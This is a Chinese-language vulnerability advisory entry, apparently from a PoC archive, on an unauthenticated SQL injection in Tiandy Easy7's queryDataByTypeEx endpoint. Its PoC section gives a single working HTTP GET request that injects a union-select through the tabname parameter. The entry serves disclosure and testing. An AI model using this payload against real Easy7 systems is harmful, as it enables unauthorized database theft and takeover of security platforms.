---
title: 天地伟业Easy7 /Easy7/rest/workbook/queryDataByTypeEx SQL 注入漏洞
cve: ''
severity: 高危
type: SQL注入
vendor: 天地伟业
product: 天地伟业Easy7
published: '2025-10-17'
poc: Public
language: http
source: https://gobysec.net/updates#Tiandy-Easy7
biupoc_url: https://poc.biu.life/ti/NqmvMRU0lTmBsvK-yzcYS4kNLCb42vfzEElG5apAByz6SYFp4sbxpwqTYAl30u9Zxcg5sNdLdMlNADSLklMi9MFlIMsOGF9ggCRrtDsuBiAPMUv656QqyeC_ucNSg304
references:
- https://mrxn.net/jswz/easy7-workbook-queryDataByTypeEx-sqli.html
- https://www.gm7.org/archives/93921
- https://cn-sec.com/archives/5203763.html
- https://ddpoc.com/DVB-2025-10265.html
- https://github.com/111ddea/test123/blob/master/%E5%A4%A9%E5%9C%B0%E4%BC%9F%E4%B8%9AEasy7-queryDataByTypeEx%20SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
---

# 天地伟业Easy7 /Easy7/rest/workbook/queryDataByTypeEx SQL 注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/NqmvMRU0lTmBsvK-yzcYS4kNLCb42vfzEElG5apAByz6SYFp4sbxpwqTYAl30u9Zxcg5sNdLdMlNADSLklMi9MFlIMsOGF9ggCRrtDsuBiAPMUv656QqyeC_ucNSg304) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入
- **影响产品**：天地伟业Easy7
- **收录日期**：2025-10-17
- **PoC 状态**：Public

## 描述

该漏洞是​​高危级SQL注入漏洞​​，攻击者无需授权即可通过精心构造的&nbsp;tabname参数窃取数据库信息甚至控制整个安防平台。

## PoC

```http
GET /Easy7/rest/workbook/queryDataByTypeEx?tabname=/*!TAB_WORKBOOK_TYPE*/where/**/1=1/**/union/**/select/**/md5(1),1 HTTP/1.1
```

独立文件：[`pocs/2025/2025_天地伟业easy7-easy7-rest-workbook-querydatabytypeex-sql-注入漏洞.http`](../../pocs/2025/2025_天地伟业easy7-easy7-rest-workbook-querydatabytypeex-sql-注入漏洞.http)


## 参考链接

- 来源：https://gobysec.net/updates#Tiandy-Easy7
- https://mrxn.net/jswz/easy7-workbook-queryDataByTypeEx-sqli.html
- https://www.gm7.org/archives/93921
- https://cn-sec.com/archives/5203763.html
- https://ddpoc.com/DVB-2025-10265.html
- https://github.com/111ddea/test123/blob/master/%E5%A4%A9%E5%9C%B0%E4%BC%9F%E4%B8%9AEasy7-queryDataByTypeEx%20SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
